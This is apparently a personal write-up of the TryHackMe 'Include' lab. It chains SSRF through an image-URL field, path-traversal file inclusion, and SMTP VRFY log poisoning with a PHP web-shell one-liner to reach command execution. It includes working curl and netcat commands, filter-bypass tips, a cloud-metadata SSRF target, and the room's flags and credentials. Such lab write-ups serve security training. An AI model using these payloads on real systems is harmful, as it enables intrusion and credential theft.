---
tags:
  - CTF
  - TryHackMe
  - writeup
  - internal-api
  - lfi
  - lfi2rce
  - log-poisoning
  - mail-log
  - php
  - ssrf
  - web
difficulty: Medium
platform: TryHackMe
date: 2026-03-25
status: Pwned ✅
flags:
  flag: THM{!50_55Rf_1S_d_k3Y??!}
---

# Include — TryHackMe

## Summary
Two web apps: a review app on port 4000 (guest:guest) and a SysMon app on port 50000. The review app has an SSRF vulnerability in the banner image URL field — use it to hit an internal API endpoint that returns base64-encoded credentials for the SysMon app. The SysMon app has an LFI vulnerability in a `?img=` parameter. Use log poisoning via the mail server (SMTP VRFY command) to achieve RCE and read the hidden flag file in `/var/www/html`.

---

## Flags

| Question | Answer |
|---|---|
| Flag after logging in to SysMon app | `THM{!50_55Rf_1S_d_k3Y??!}` |
| Hidden text file in /var/www/html | `THM{505eb0fb8a9f32853b4d955e1f9123ea}` |

---

## Enumeration
```bash
nmap -sVC -T4 <IP>
# 22/SSH
# 25/SMTP
# 110/POP3, 143/IMAP (mail services)
# 4000/HTTP (Review app — guest:guest)
# 50000/HTTP (SysMon app — needs creds)
```

---

## Step 1 — SSRF via Banner Image URL → Internal API Credentials

Log in to port 4000 as `guest:guest`. Navigate to **Settings** — there is a "Banner Image URL" field that the server fetches server-side.

```bash
# Test SSRF: point banner URL at internal API endpoint
# Set banner URL to:
http://127.0.0.1/api/getservicestatus

# Result returns base64-encoded JSON
# Decode:
echo "<b64_value>" | base64 -d
# {"secretKey":"superSecretKey123","confidentialInfo":"..."}

# Try second internal API
http://127.0.0.1/api/getUserCredentials

# Decode response:
# {"ReviewAppUsername":"admin","ReviewAppPassword":"admin@!!!",
#  "SysMonAppUsername":"administrator","SysMonAppPassword":"S$9$qk6d#**LQU"}
```

> [!tip] SSRF via Image URL Fields
> Any field where the server fetches a URL server-side (image URLs, webhooks, redirects) is a potential SSRF vector. Always test with `http://127.0.0.1/` and internal API paths.

Log in to SysMon app at port 50000 with `administrator:S$9$qk6d#**LQU`.

```
Flag 1: THM{!50_55Rf_1S_d_k3Y??!}
```

---

## Step 2 — LFI in SysMon App

After logging in to SysMon, find the `?img=` parameter used to load profile images.

```bash
# Test LFI
http://<IP>:50000/profile.php?img=../../../../etc/passwd

# Path traversal works — LFI confirmed
# Can read arbitrary files the web server has access to
```

---

## Step 3 — Log Poisoning via SMTP → RCE

The server runs an SMTP mail service. The `VRFY` command logs input to `/var/log/mail.log`. Inject PHP code through VRFY, then include the log via LFI to execute it.

```bash
# Connect to SMTP and inject PHP via VRFY
nc <IP> 25
HELO test
VRFY <?php system($_GET['cmd']); ?>
# Server returns a 501/550 error but logs the command

> [!important] Two-Step LFI to RCE via Log Poisoning
> Step 1: Inject PHP code into a log file via a service (SMTP VRFY, SSH, syslog). Step 2: Include that log via LFI — the web server executes any PHP tags found in the log regardless of file extension.
```

```bash
# Now use LFI to include the mail log and pass a command
curl "http://<IP>:50000/profile.php?img=../../../../var/log/mail.log&cmd=ls+/var/www/html" \
  -H "Cookie: PHPSESSID=<your_session>"

# Output shows files in /var/www/html including the hidden .txt file
# Filename: 505eb0fb8a9f32853b4d955e1f9123ea.txt

# Read the hidden file
curl "http://<IP>:50000/profile.php?img=../../../../var/log/mail.log&cmd=cat+/var/www/html/505eb0fb8a9f32853b4d955e1f9123ea.txt" \
  -H "Cookie: PHPSESSID=<your_session>"
```

```
Flag 2: THM{505eb0fb8a9f32853b4d955e1f9123ea}
```

---

## Attack Chain Summary

```
Port 4000 review app (guest:guest)
  → Settings: banner image URL → SSRF vector
  → Point to http://127.0.0.1/api/getUserCredentials
  → Decode base64 response → SysMon credentials
  → Login to port 50000 SysMon → Flag 1

  → SysMon: profile.php?img= → LFI via path traversal
  → SMTP port 25: VRFY <?php system($_GET['cmd']); ?> → logged to mail.log
  → LFI to include /var/log/mail.log + &cmd= → RCE
  → ls /var/www/html → find hidden .txt file
  → cat file → Flag 2
```

---

## Key Concepts

**SSRF via profile/banner image URL**
Image URL fields that the server fetches server-side are reliable SSRF entry points. Changing the URL to `http://127.0.0.1/api/...` routes the request through the server, bypassing any firewall rules that prevent external access to internal APIs. The response is delivered back to the user (often as base64 in the page source).

**LFI via path traversal**
`?img=../../../../etc/passwd` works when user input is directly concatenated to a base path without normalization. `../` sequences walk up the directory tree. Filters looking for `../` can often be bypassed with `....//` (double-dot double-slash) or URL encoding.

**Log poisoning (SMTP VRFY → mail.log)**
SMTP servers log many commands including `VRFY` (verify user exists). If you can inject PHP code into a log that the web server can read via LFI, the PHP interpreter will execute it when the log is included. The `VRFY` command is particularly useful because the input appears verbatim in the log entry.

**The two-step LFI2RCE via log poisoning**
1. Inject PHP code into a log file via a service (SMTP, SSH, syslog)
2. Include that log via LFI — web server runs PHP found in the log

Works because Apache/PHP processes anything that looks like PHP tags (`<?php ... ?>`) when including a file, regardless of the file extension.

---

## Tools

| Tool | Purpose |
|---|---|
| Burp Suite | Intercept SSRF banner URL request |
| `nc` / `telnet` | SMTP VRFY command to inject PHP into mail.log |
| `curl` | LFI + RCE via `&cmd=` parameter |

---

## Lessons Learned

1. **Any field that makes a server-side HTTP request is a potential SSRF vector.** Image URLs, webhook URLs, redirect targets — all deserve testing with `http://127.0.0.1/` and `http://169.254.169.254/` payloads. Internal APIs often expose credentials or sensitive config.

2. **Log poisoning is viable whenever LFI + a writable log intersect.** SMTP, SSH auth logs, syslog — any service that logs user input can be turned into a code injection channel when LFI lets you include that log. Check available services alongside LFI.

> [!warning] Base64 Responses Look Like Random Data
> When SSRF returns what looks like gibberish, always try base64 decode before assuming the response is useless. Internal APIs frequently return encoded payloads.

3. **Base64-encoded API responses need decoding, not just pattern matching.** When SSRF returns what looks like random data, always try base64 decode before assuming the response is useless.

---

## Tools Used

| Tool | Purpose |
|------|---------|
| `nmap` | Port scanning / service enumeration |
| `Burp Suite` | HTTP proxy / request manipulation |
| `netcat` | Reverse shell listener / networking |
| `curl` | HTTP requests / API interaction |
| `ssh` | Remote shell access |

---

*TryHackMe — Include | Pwned*
